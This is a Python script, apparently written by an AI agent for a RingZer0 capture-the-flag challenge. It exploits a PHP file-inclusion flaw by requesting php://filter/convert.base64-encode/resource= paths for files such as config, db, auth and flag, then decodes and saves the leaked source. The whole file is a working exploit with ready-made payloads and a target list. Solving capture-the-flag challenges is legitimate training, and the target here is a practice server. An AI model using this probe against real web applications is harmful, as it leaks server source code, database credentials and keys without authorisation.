#!/usr/bin/env python3
import base64
import re
from pathlib import Path
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10350/"
OUT = Path("solve/attempt-codex-01/source_probe")
FILES = [
    "index",
    "login",
    "home",
    "config",
    "db",
    "database",
    "auth",
    "jwt",
    "vendor/autoload",
    "flag",
]


def strip_html(text):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", text)).strip()


def extract_b64ish(text):
    chunks = re.findall(r"[A-Za-z0-9+/=]{80,}", text)
    return chunks


def main():
    OUT.mkdir(parents=True, exist_ok=True)
    session = requests.Session()
    session.headers.update({"User-Agent": "codex-ctf-source-probe/1.0"})
    for name in FILES:
        route = "php://filter/convert.base64-encode/resource=" + name
        url = BASE + quote(route, safe="/:=.-")
        resp = session.get(url, timeout=15, allow_redirects=False)
        body = resp.text
        (OUT / (name.replace("/", "_") + ".raw.html")).write_text(body, encoding="utf-8", errors="replace")
        print(f"=== {name} status={resp.status_code} len={len(body)} ===")
        hits = extract_b64ish(body)
        decoded_any = False
        for i, hit in enumerate(hits[:5]):
            try:
                decoded = base64.b64decode(hit, validate=False)
            except Exception as exc:
                print("  decode_error", exc)
                continue
            if b"<?php" in decoded or b"FLAG-" in decoded or b"function" in decoded or b"$" in decoded:
                decoded_any = True
                out = OUT / (name.replace("/", "_") + f".decoded{i}.php")
                out.write_bytes(decoded)
                print(f"  decoded_file={out} bytes={len(decoded)}")
                print(decoded[:1000].decode("utf-8", errors="replace"))
        if not decoded_any:
            print("  no decoded source; text:", strip_html(body)[:300])


if __name__ == "__main__":
    raise SystemExit(main())
